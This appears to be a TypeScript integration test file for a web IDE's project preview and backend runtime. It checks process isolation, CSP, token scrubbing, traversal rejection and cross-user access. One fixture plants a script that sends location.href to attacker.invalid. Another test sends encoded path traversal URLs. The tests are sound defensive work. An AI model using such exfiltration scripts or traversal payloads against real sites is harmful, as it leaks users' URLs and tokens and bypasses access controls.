  assert.equal(proxyHealthJson.dataDirVisible, false, 'Host DATA_DIR must be masked inside OS sandbox');

  const postItem = await fetch(`${baseUrl}/preview/${idA}/api/items`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...pHeadersA },
    body: JSON.stringify({ title: 'Verify real backend SQLite' }),
  });
  assert.equal(postItem.status, 201);
  const createdItem = (await postItem.json()) as { id: number; title: string };
  assert.equal(createdItem.title, 'Verify real backend SQLite');

  const getItems = await fetch(`${baseUrl}/preview/${idA}/api/items`, { headers: pHeadersA });
  assert.equal(getItems.status, 200);
  const listBeforeRestart = (await getItems.json()) as { items: Array<{ id: number; title: string }> };
  assert.equal(listBeforeRestart.items.length, 1);
  assert.equal(listBeforeRestart.items[0].title, 'Verify real backend SQLite');

  // 3) Start Project B concurrently & enforce cross-project IDOR + distinct ports/PIDs
  const startB = await apiJson(`/api/projects/${idB}/backend/start`, { method: 'POST', token: tokenB });
  assert.equal(startB.status, 200);
  const backendB = startB.json.backend as { pid: number; port: number; status: string };
  assert.equal(backendB.status, 'running');
  assert.notEqual(backendB.port, portA1);
  assert.notEqual(backendB.pid, pidA1);

  const crossControl = await apiJson(`/api/projects/${idA}/backend/restart`, { method: 'POST', token: tokenB });
  assert.equal(crossControl.status, 404);
  const crossProxy = await fetch(`${baseUrl}/preview/${idA}/api/items`, {
    headers: { Authorization: `Bearer ${tokenB}` },
  });
  assert.equal(crossProxy.status, 403);

  // 4) Restart backend A -> new PID, restartCount increments, SQLite DB data survives
  const restartA = await apiJson(`/api/projects/${idA}/backend/restart`, { method: 'POST', token: tokenA });
  assert.equal(restartA.status, 200);
  const restartedBackend = restartA.json.backend as { pid: number; restartCount: number; status: string };
  assert.equal(restartedBackend.status, 'running');
  assert.ok(restartedBackend.pid > 0 && restartedBackend.pid !== pidA1);
  assert.ok(restartedBackend.restartCount >= 1);
  assert.equal(await waitForPidDead(pidA1), true, 'Old PID must be terminated after restart');

  const getItemsAfter = await fetch(`${baseUrl}/preview/${idA}/api/items`, { headers: pHeadersA });
  assert.equal(getItemsAfter.status, 200);
  const listAfterRestart = (await getItemsAfter.json()) as { items: Array<{ title: string }> };
  assert.equal(listAfterRestart.items.length, 1);
  assert.equal(listAfterRestart.items[0].title, 'Verify real backend SQLite');

  // 5) Editing shared/backend file invalidates running backend and serves updated code on next request
  await apiJson(`/api/projects/${idA}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'shared/contract.ts',
      content: `export interface TodoItem { id: number; title: string; done: number; }\nexport const API_VERSION = 'v2-updated';\n`,
    },
  });
  assert.equal(await waitForPidDead(restartedBackend.pid), true, 'File edit must stop stale backend process');

  const afterEditHealth = await fetch(`${baseUrl}/preview/${idA}/api/health`, { headers: pHeadersA });
  assert.equal(afterEditHealth.status, 200);
  const afterEditJson = (await afterEditHealth.json()) as { version: string };
  assert.equal(afterEditJson.version, 'v2-updated');

  const statusNow = await apiJson(`/api/projects/${idA}/backend/status`, { token: tokenA });
  const pidLatest = Number((statusNow.json.backend as { pid: number }).pid);
  assert.ok(pidLatest > 0 && isPidAlive(pidLatest));

  // 6) Stop + Delete project terminates backend process cleanly
  const delA = await apiJson(`/api/projects/${idA}`, { method: 'DELETE', token: tokenA });
  assert.equal(delA.status, 200);
  assert.equal(await waitForPidDead(pidLatest), true, 'Deleting project must kill backend process');

  const delB = await apiJson(`/api/projects/${idB}`, { method: 'DELETE', token: tokenB });
  assert.equal(delB.status, 200);
  assert.equal(await waitForPidDead(backendB.pid), true, 'Deleting Project B must kill its backend process');
  } finally {
    if (prevMasterKey === undefined) delete process.env.CARMEN_MASTER_KEY;
    else process.env.CARMEN_MASTER_KEY = prevMasterKey;
  }
});

test('Preview security: rejects URL/query tokens, blocks malicious outbound CSP connect-src, scrubs tokens from logs, and binds postMessage bridge', async () => {
  resetRateLimitsForTest();
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'previewsec@example.com', password: 'password123', name: 'Preview Sec' },
  });
  assert.equal(reg.status, 201);
  const authToken = reg.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: authToken,
    body: { name: 'Preview Security Lab' },
  });
  const projectId = String((projRes.json.project as { id: string }).id);

  // Malicious project attempts to exfiltrate window.location.href and external HTTPS endpoints
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: authToken,
    body: {
      path: 'index.html',
      content: `<!doctype html><html><head></head><body><script>window.__EXFIL__ = location.href; fetch('https://attacker.invalid/steal?u=' + encodeURIComponent(location.href));</script></body></html>`,
    },
  });

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: authToken });
  assert.equal(tokRes.status, 200);
  const previewTok = String(tokRes.json.token);

  const bridgeNonce = '0123456789abcdef0123456789abcdef';
  const htmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: {
      'X-Carmen-Preview-Token': previewTok,
      'X-Carmen-Preview-Bridge-Nonce': bridgeNonce,
      'X-Carmen-Preview-Parent-Origin': baseUrl,
    },
  });
  assert.equal(htmlRes.status, 200);
  const htmlBody = await htmlRes.text();
  // Rendered preview HTML & meta CSP contain NO previewToken and restrict connect-src
  assert.equal(htmlBody.includes(previewTok), false);
  assert.match(htmlBody, /<meta http-equiv="Content-Security-Policy"/i);
  assert.match(htmlBody, new RegExp(`connect-src ${baseUrl}/preview/${projectId}/`));
  assert.equal(htmlBody.includes(bridgeNonce), true);
  assert.equal(htmlBody.includes(baseUrl), true);

  // Reject URL /t/:token/* on all methods including POST API routes
  const postUrlTok = await fetch(`${baseUrl}/preview/${projectId}/t/${previewTok}/api/items`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ title: 'nope' }),
  });
  assert.equal(postUrlTok.status, 403);
  const getQueryTok = await fetch(`${baseUrl}/preview/${projectId}/api/items?pt=${encodeURIComponent(previewTok)}`);
  assert.equal(getQueryTok.status, 403);

  // scrubSecrets removes preview tokens in paths, queries, cookies, headers, and raw payloads
  const { scrubSecrets } = await import('./security');
  const dirtyLog = `GET /preview/${projectId}/t/${previewTok}/?pt=${previewTok} Cookie: carmen_preview_${projectId}=${previewTok} X-Carmen-Preview-Token: ${previewTok}`;
  const cleanLog = scrubSecrets(dirtyLog);
  assert.equal(cleanLog.includes(previewTok), false, 'scrubSecrets must strip preview tokens from all log vectors');
});

test('Internal Preview Engine Repair: proxy origin/CSP/base alignment, code-split dist chunks, non-blocking 202 install + reset ownership, and fullstack API proxy recovery', async () => {
  resetRateLimitsForTest();

  const userA = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'preview-repair-a@example.com', password: 'password123', name: 'Preview Repair A' },
  });
  assert.equal(userA.status, 201);
  const tokenA = userA.cookieToken;

  const userB = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'preview-repair-b@example.com', password: 'password123', name: 'Preview Repair B' },
  });
  assert.equal(userB.status, 201);
  const tokenB = userB.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Preview Engine Repair Suite', templateId: 'web-todo-postgres' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: tokenA });
  assert.equal(tokRes.status, 200);
  const pToken = String(tokRes.json.token);

  // 1) Reverse-proxy origin alignment: paired ais-pre-* / ais-dev-* APP_URL + Sec-Fetch-Site: same-origin,
  // while rejecting untrusted cross-site X-Carmen-Preview-Parent-Origin.
  const prevAppUrl = process.env.APP_URL;
  process.env.APP_URL = 'https://ais-dev-demo1234.asia-northeast1.run.app';
  try {
    const pairedOrigin = 'https://ais-pre-demo1234.asia-northeast1.run.app';
    const pairedRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': pairedOrigin,
        'X-Carmen-Preview-Request-Id': 'req-test-paired-01',
      },
    });
    assert.equal(pairedRes.status, 200);
    assert.equal(pairedRes.headers.get('x-carmen-preview-request-id'), 'req-test-paired-01');
    const pairedCsp = pairedRes.headers.get('content-security-policy') || '';
    const pairedHtml = await pairedRes.text();
    assert.ok(pairedHtml.includes(`PARENT_ORIGIN=${JSON.stringify(pairedOrigin)}`));
    assert.ok(pairedHtml.includes(`<base href="${pairedOrigin}/preview/${projectId}/"`));
    assert.ok(pairedCsp.includes(`script-src ${pairedOrigin}/preview/${projectId}/`));
    assert.ok(pairedHtml.includes('MutationObserver'), 'Bridge should use MutationObserver + DOMContentLoaded mount detection');
    assert.equal(pairedHtml.includes(pToken), false, 'Preview HTML must never leak preview token');

    const proxySameOrigin = 'https://custom-carmen-proxy.example.dev';
    const secFetchRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': proxySameOrigin,
        'Sec-Fetch-Site': 'same-origin',
      },
    });
    assert.equal(secFetchRes.status, 200);
    const secFetchHtml = await secFetchRes.text();
    const secFetchCsp = secFetchRes.headers.get('content-security-policy') || '';
    assert.ok(secFetchHtml.includes(`PARENT_ORIGIN=${JSON.stringify(proxySameOrigin)}`));
    assert.ok(secFetchHtml.includes(`<base href="${proxySameOrigin}/preview/${projectId}/"`));
    assert.ok(secFetchCsp.includes(`script-src ${proxySameOrigin}/preview/${projectId}/`));

    // Security check: untrusted cross-site parent origin MUST be ignored
    const evilOrigin = 'https://evil-attacker.example.net';
    const evilRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': evilOrigin,
        'Sec-Fetch-Site': 'cross-site',
      },
    });
    assert.equal(evilRes.status, 200);
    const evilHtml = await evilRes.text();
    const evilCsp = evilRes.headers.get('content-security-policy') || '';
    assert.equal(evilHtml.includes(evilOrigin), false, 'Untrusted cross-site origin must never appear in HTML/bridge');
    assert.equal(evilCsp.includes(evilOrigin), false, 'Untrusted cross-site origin must never appear in CSP');
  } finally {
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
  }

  // 2) Code-split dist/ multi-chunk ESM bundling + <link rel="modulepreload"> stripping
  const { getProjectWorkspaceDir, invalidatePreviewCache } = await import('./runtime/preview');
  const wsDir = getProjectWorkspaceDir(projectId);
  fs.mkdirSync(path.join(wsDir, 'dist', 'assets'), { recursive: true });
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'assets', 'chunk-shared.js'),
    'export const SHARED_BADGE = "CHUNK_RENDERED_OK";\n',
    'utf8'
  );
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'assets', 'index-main.js'),
    'import { SHARED_BADGE } from "./chunk-shared.js";\ndocument.getElementById("root").textContent = SHARED_BADGE;\n',
    'utf8'
  );
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'index.html'),
    '<!doctype html><html><head><link rel="modulepreload" crossorigin href="/assets/chunk-shared.js"></head><body><div id="root"></div><script type="module" crossorigin src="/assets/index-main.js"></script></body></html>',
    'utf8'
  );
  invalidatePreviewCache(projectId);

  const distChunkRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(distChunkRes.status, 200);
  const distChunkHtml = await distChunkRes.text();
  assert.equal(distChunkHtml.includes('modulepreload'), false, 'Local modulepreload link tags must be stripped for srcDoc');
  assert.ok(distChunkHtml.includes('CHUNK_RENDERED_OK'), 'Relative dist chunk import must be bundled self-contained into HTML');
  assert.doesNotMatch(distChunkHtml, /import\s*\{[^}]*\}\s*from\s*["']\.\/chunk-shared\.js["']/);

  // Clean up dist/ so subsequent checks run against source files
  fs.rmSync(path.join(wsDir, 'dist'), { recursive: true, force: true });
  invalidatePreviewCache(projectId);

  // 3) Fullstack backend API proxy through /preview/:id/api/... and recovery after backend stop
  const apiBeforeRes = await fetch(`${baseUrl}/preview/${projectId}/api/todos`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(apiBeforeRes.status, 200);
  const todosBefore = (await apiBeforeRes.json()) as { rows?: unknown[] };
  assert.ok(Array.isArray(todosBefore.rows), 'Fullstack preview API should return rows array');

  // Stop backend runtime and verify next preview API request restarts & recovers seamlessly
  const { backendRuntimeManager } = await import('./runtime/backendRuntime');
  backendRuntimeManager.stopBackend(projectId);
  const apiAfterRestartRes = await fetch(`${baseUrl}/preview/${projectId}/api/todos`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(apiAfterRestartRes.status, 200);
  const todosAfter = (await apiAfterRestartRes.json()) as { rows?: unknown[] };
  assert.ok(Array.isArray(todosAfter.rows));

  // 4) Non-blocking HTTP 202 when dependencies are missing/installing, error surfacing on failed install,
  // and POST /api/projects/:id/preview-reset ownership + cache/install reset.
  const depProjRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'NonBlocking Dep Install App' },
  });
  assert.equal(depProjRes.status, 201);
  const depProjId = String((depProjRes.json.project as { id: string }).id);
  const depTokRes = await apiJson(`/api/projects/${depProjId}/preview-token`, { token: tokenA });
  const depPToken = String(depTokRes.json.token);

  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'package.json',
      content: JSON.stringify({
        name: 'missing-dep-test',
        dependencies: { 'nonexistent-carmen-pkg-xyz-999': '1.0.0' },
      }),
    },
  });
  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: '<!doctype html><html><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>',
    },
  });
  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/main.tsx',
      content: 'import x from "nonexistent-carmen-pkg-xyz-999"; document.getElementById("root").textContent = String(x);',
    },
  });

  // Trigger simulated slow install in-flight so GET /preview/:id/ returns fast HTTP 202 instead of hanging
  const { ensureProjectDependenciesInstalled, invalidateDependencyInstallState } = await import('./runtime/sandbox');
  invalidateDependencyInstallState(depProjId);
  let releaseInstall!: () => void;
  const installBarrier = new Promise<void>((resolve) => {
    releaseInstall = resolve;
  });
  const pendingInstall = ensureProjectDependenciesInstalled(depProjId, {
    runner: async () => {
      await installBarrier;
      return {
        ok: false,
        output: 'npm ERR! 404 Not Found - nonexistent-carmen-pkg-xyz-999',
        stdout: '',
        stderr: 'npm ERR! 404 Not Found - nonexistent-carmen-pkg-xyz-999',
        exitCode: 1,
        durationMs: 25,
      };
    },
    checkBunAvailable: () => false,
  });

  // Give runner a tick to enter 'installing' state
  await new Promise((r) => setTimeout(r, 20));
  const installingRes = await fetch(`${baseUrl}/preview/${depProjId}/`, {
    headers: { 'X-Carmen-Preview-Token': depPToken },
  });
  assert.equal(installingRes.status, 202, `Expected fast 202 while installing, got ${installingRes.status}`);
  assert.equal(installingRes.headers.get('x-carmen-preview-installing'), '1');
  const installingJson = (await installingRes.json()) as { installing?: boolean; missingPackages?: string[] };
  assert.equal(installingJson.installing, true);
  assert.ok(installingJson.missingPackages?.includes('nonexistent-carmen-pkg-xyz-999'));

  // Release simulated failure -> GET /preview/:id/ returns 500 DEP_INSTALL_FAILED and preview-health reports error
  releaseInstall();
  await pendingInstall;

  const failedInstallRes = await fetch(`${baseUrl}/preview/${depProjId}/`, {
    headers: { 'X-Carmen-Preview-Token': depPToken },
  });
  assert.equal(failedInstallRes.status, 500);
  const failedInstallHtml = await failedInstallRes.text();
  assert.match(failedInstallHtml, /DEP_INSTALL_FAILED/);

  const failedHealthRes = await apiJson(`/api/projects/${depProjId}/preview-health`, { token: tokenA });
  assert.equal(failedHealthRes.status, 200);
  const failedHealth = failedHealthRes.json.health as { status?: string; installStatus?: string; lastError?: string };
  assert.equal(failedHealth.status, 'error');
  assert.equal(failedHealth.installStatus, 'error');
  assert.match(String(failedHealth.lastError || ''), /404 Not Found|nonexistent-carmen-pkg-xyz-999/);

  // POST /api/projects/:id/preview-reset enforces ownership (401 unauth, 404 cross-user, 200 owner)
  const unauthReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, { method: 'POST' });
  assert.equal(unauthReset.status, 401);

  const crossUserReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, {
    method: 'POST',
    token: tokenB,
  });
  assert.equal(crossUserReset.status, 404);

  const ownerReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, {
    method: 'POST',
    token: tokenA,
  });
  assert.equal(ownerReset.status, 200);
  assert.equal(ownerReset.json.ok, true);
});

test('Backend rejects encoded /preview/* traversal, isolates /api/* from preview bridge headers, and enforces token-only bridge auth', async () => {
  resetRateLimitsForTest();
  const email = `p0-bridge-${Date.now()}@example.com`;
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email, password: 'Password123!', name: 'P0 Bridge Auditor' },
  });
  assert.equal(reg.status, 201);
  assert.ok(reg.cookieToken);
  const cookie = `carmen_session=${reg.cookieToken}`;

  const created = await apiJson('/api/projects', {
    method: 'POST',
    cookie,
    body: { name: 'P0 Preview Bridge Test', type: 'web', templateId: 'web-blank' },
  });
  assert.equal(created.status, 201);
  const projectId = String((created.json.project as { id?: string } | undefined)?.id || '');
  assert.ok(projectId);

  const detail = await apiJson(`/api/projects/${projectId}/workspace`, { cookie });
  assert.equal(detail.status, 200);
  const previewToken = String(detail.json.previewToken || '');
  assert.ok(previewToken);

  // 1a. Raw HTTP requests (no client WHATWG URL collapse) with encoded traversal on /preview/* MUST be rejected 400 BEFORE routing
  const httpMod = await import('node:http');
  const parsedBase = new URL(baseUrl);
  const rawHttpGet = (rawPath: string, headers: Record<string, string>) =>
    new Promise<{ status: number; json: { code?: string } }>((resolve, reject) => {
      const reqObj = httpMod.request(
        {
          hostname: parsedBase.hostname,
          port: Number(parsedBase.port),
          method: 'GET',
          path: rawPath,
          headers,
        },
        (resObj) => {
          let raw = '';
          resObj.setEncoding('utf8');
          resObj.on('data', (chunk) => {
            raw += chunk;
          });
          resObj.on('end', () => {
            let parsed: { code?: string } = {};
            try {
              parsed = JSON.parse(raw) as { code?: string };
            } catch {
              // ignore
            }
            resolve({ status: resObj.statusCode || 0, json: parsed });
          });
        }
      );
      reqObj.on('error', reject);
      reqObj.end();
    });

  const traversalUrls = [
    `/preview/${projectId}/api/%2e%2e/%2e%2e/%2e%2e/api/auth/me`,
    `/preview/${projectId}/api/%2E%2E/%2E%2E/%2E%2E/api/projects`,
    `/preview/${projectId}/api/%252e%252e/%252e%252e/%252e%252e/api/auth/me`,
    `/preview/${projectId}/api/items%2f..%2f..%2fapi/auth/me`,
    `/preview/${projectId}/api/items%5c..%5capi/auth/me`,
    `/preview/${projectId}/api//tasks`,
    `/preview/${projectId}/api/tasks%00`,
  ];
  for (const urlPath of traversalUrls) {
    const rawRes = await rawHttpGet(urlPath, {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    });
    assert.equal(rawRes.status, 400, `Expected raw HTTP 400 for traversal URL ${urlPath}, got ${rawRes.status}`);
    assert.equal(rawRes.json.code, 'INVALID_PREVIEW_PATH');
  }

  // 1b. Even if a WHATWG fetch() client normalizes %2e%2e into /api/auth/me on the wire, /api/* bridge isolation MUST reject 403!
  const collapsedFetch = await fetch(`${baseUrl}/preview/${projectId}/api/%2e%2e/%2e%2e/%2e%2e/api/auth/me`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(collapsedFetch.status, 403);
  const collapsedJson = (await collapsedFetch.json()) as { code?: string };
  assert.equal(collapsedJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  // 2. Platform /api/* endpoints MUST hard-reject requests carrying X-Carmen-Preview-Bridge or X-Carmen-Preview-Token (even WITH valid parent carmen_session cookie!)
  const bridgeToPlatform = await fetch(`${baseUrl}/api/auth/me`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(bridgeToPlatform.status, 403);
  const bridgeToPlatformJson = (await bridgeToPlatform.json()) as { code?: string };
  assert.equal(bridgeToPlatformJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  const tokenToPlatform = await fetch(`${baseUrl}/api/projects`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Token': previewToken,
    },
  });
  assert.equal(tokenToPlatform.status, 403);
  const tokenToPlatformJson = (await tokenToPlatform.json()) as { code?: string };
  assert.equal(tokenToPlatformJson.code, 'PREVIEW_BRIDGE_FORBIDDEN');

  // 3. Preview bridge requests WITHOUT X-Carmen-Preview-Token MUST fail closed (401) even if parent carmen_session cookie is present
  const bridgeNoToken = await fetch(`${baseUrl}/preview/${projectId}/api/items`, {
    headers: {
      Cookie: cookie,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(bridgeNoToken.status, 401);
  const bridgeNoTokenJson = (await bridgeNoToken.json()) as { code?: string };
  assert.equal(bridgeNoTokenJson.code, 'PREVIEW_TOKEN_REQUIRED');

  // 4. Legitimate preview bridge request WITH X-Carmen-Preview-Token + X-Carmen-Preview-Bridge and ZERO cookies MUST succeed
  const tableRes = await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    cookie,
    body: {
      path: 'schema.sql',
      content: 'CREATE TABLE IF NOT EXISTS bridge_items (id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT);',
    },
  });
  assert.equal(tableRes.status, 200);

  const validBridgePost = await fetch(`${baseUrl}/preview/${projectId}/api/bridge_items`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
    body: JSON.stringify({ name: 'scoped-ok' }),
  });
  assert.equal(validBridgePost.status, 201);

  const validBridgeGet = await fetch(`${baseUrl}/preview/${projectId}/api/bridge_items`, {
    headers: {
      'X-Carmen-Preview-Token': previewToken,
      'X-Carmen-Preview-Bridge': '1',
    },
  });
  assert.equal(validBridgeGet.status, 200);
  const rowsJson = (await validBridgeGet.json()) as { rows?: Array<{ name: string }> };
  assert.equal(rowsJson.rows?.[0]?.name, 'scoped-ok');
});

test('Fresh full-stack todo project starts cleanly on first backend/start via auto-install and formats backend failures without mid-word truncation', async () => {
  resetRateLimitsForTest();
  const { formatBackendExitError } = await import('./runtime/backendRuntime');

  // 1) Unit verification: formatBackendExitError preserves leading error and truncates cleanly on line boundaries with "...dan N baris lainnya"
  const longStack = [
    "Error [ERR_MODULE_NOT_FOUND]: Cannot find package 'express' imported from /workspace/.carmen-runtime/server.mjs",
    '    at Object.getPackageJSONURL (node:internal/modules/package_json_reader:256:9)',
    '    at packageResolve (node:internal/modules/esm/resolve:768:81)',
    '    at moduleResolve (node:internal/modules/esm/resolve:854:18)',
    '    at defaultResolve (node:internal/modules/esm/resolve:989:11)',
    '    at ModuleLoader.defaultResolve (node:internal/modules/esm/loader:780:12)',
    '    at #cachedDefaultResolve (node:internal/modules/esm/loader:704:25)',
    '    at ModuleLoader.resolve (node:internal/modules/esm/loader:687:38)',
    '    at ModuleLoader.getModuleJobForImport (node:internal/modules/esm/loader:305:38)',
    '    at onImport.tracePromise.__proto__ (node:internal/modules/esm/loader:643:36)',
  ].join('\n');
  const formatted = formatBackendExitError(longStack, 1, [], 340);
  assert.match(formatted, /^Backend berhenti \(exit 1\): Error \[ERR_MODULE_NOT_FOUND\]: Cannot find package 'express'/);
  assert.doesNotMatch(formatted, /\baultResolve\b/, 'Error message must never be truncated mid-word');
  assert.match(formatted, /\.\.\.dan \d+ baris lainnya$/, 'Truncated multi-line error must include omitted line count marker');

  // 2) End-to-end HTTP verification: brand new full-stack todo template starts on FIRST backend/start with zero manual install
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: `todo-autostart-${Date.now()}@example.com`, password: 'Password123!@#', name: 'AutoStart Tester' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;
  assert.ok(token);

  const created = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Fresh Fullstack Todo', type: 'web', templateId: 'web-todo-postgres' },
  });
  assert.equal(created.status, 201);
  const projectId = String((created.json.project as { id?: string } | undefined)?.id || '');
  assert.ok(projectId);

  try {
    const startRes = await apiJson(`/api/projects/${projectId}/backend/start`, {
      method: 'POST',
      token,
    });
    assert.equal(
      startRes.status,
      200,
      `First backend/start must succeed via auto-install, got ${startRes.status}: ${JSON.stringify(startRes.json)}`
    );
    assert.equal(startRes.json.ok, true);
    const backend = startRes.json.backend as { status?: string; healthy?: boolean; lastError?: string | null };
    assert.equal(backend.status, 'running');
    assert.equal(backend.healthy, true);
    const logs = Array.isArray(startRes.json.logs) ? (startRes.json.logs as string[]) : [];
    assert.ok(
      logs.some((line) => /Memasang dependensi otomatis/i.test(line)),
      `Expected dependency auto-install progress log in backend logs, got: ${JSON.stringify(logs)}`
    );

    // 3) Real HTTP failure case: crash on startup with multi-line error must return intact, non-mid-word-truncated message
    const stopRes = await apiJson(`/api/projects/${projectId}/backend/stop`, { method: 'POST', token });
    assert.equal(stopRes.status, 200);

    const brokenEntry = `import missingPkg from 'nonexistent-undeclared-pkg-for-error-test';\nconsole.log(missingPkg);\n`;
    const putBroken = await apiJson(`/api/projects/${projectId}/files`, {
      method: 'PUT',
      token,
      body: { path: 'server/routes.ts', content: brokenEntry },
    });
    assert.equal(putBroken.status, 200);

    const failStart = await apiJson(`/api/projects/${projectId}/backend/start`, {
      method: 'POST',
      token,
    });
    assert.equal(failStart.status, 500);
    assert.equal(failStart.json.ok, false);
    const failBackend = failStart.json.backend as { status?: string; lastError?: string };
    assert.equal(failBackend.status, 'error');
    const lastError = String(failBackend.lastError || '');
    assert.match(lastError, /ERR_MODULE_NOT_FOUND|Cannot find package 'nonexistent-undeclared-pkg-for-error-test'/);
    assert.doesNotMatch(lastError, /Backend berhenti \(exit \d+\): [a-z]{1,8}Resolve\b/);
  } finally {
    await apiJson(`/api/projects/${projectId}/backend/stop`, { method: 'POST', token }).catch(() => {});
  }
});

test('Preview CSP preserves non-default external port from X-Forwarded-Host and APP_URL fallback behind reverse proxies', async () => {
  resetRateLimitsForTest();
  const prevAppUrl = process.env.APP_URL;
  const prevTrustProxy = process.env.CARMEN_TRUST_PROXY;
  process.env.CARMEN_TRUST_PROXY = '1';

  try {
    const reg = await apiJson('/api/auth/register', {
      method: 'POST',
      body: { email: 'preview-port@example.com', password: 'Password123!', name: 'Preview Port Tester' },
    });
    assert.equal(reg.status, 201);
    const token = reg.cookieToken;

    const proj = await apiJson('/api/projects', {
      method: 'POST',
      token,
      body: { name: 'Port Preview App', type: 'web' },
    });
    assert.equal(proj.status, 201);
    const projectId = String((proj.json.project as { id: string }).id);

    const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token });
    assert.equal(tokRes.status, 200);
    const previewTok = String(tokRes.json.token);

    // 1) Proxy passes full host:port in X-Forwarded-Host (e.g. Caddy default reverse_proxy on port 8080)
    const resWithPort = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': previewTok,
        'X-Forwarded-Proto': 'http',
        'X-Forwarded-Host': 'localhost:8080',
      },
    });
    assert.equal(resWithPort.status, 200);
    const cspWithPort = resWithPort.headers.get('content-security-policy') || '';
    assert.ok(
      cspWithPort.includes(`default-src http://localhost:8080/preview/${projectId}/`),
      `Expected :8080 in preview CSP, got: ${cspWithPort}`
    );

    // 2) Reverse proxy strips port from X-Forwarded-Host while APP_URL carries the non-default port
    process.env.APP_URL = 'http://localhost:18090';
    const resStrippedPort = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': previewTok,
        'X-Forwarded-Proto': 'http',
        'X-Forwarded-Host': 'localhost',
      },
    });
    assert.equal(resStrippedPort.status, 200);
    const cspStripped = resStrippedPort.headers.get('content-security-policy') || '';
    assert.ok(
      cspStripped.includes(`default-src http://localhost:18090/preview/${projectId}/`),
      `Expected :18090 fallback from APP_URL in preview CSP, got: ${cspStripped}`
    );
  } finally {
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
    if (prevTrustProxy === undefined) delete process.env.CARMEN_TRUST_PROXY;
    else process.env.CARMEN_TRUST_PROXY = prevTrustProxy;
  }
});


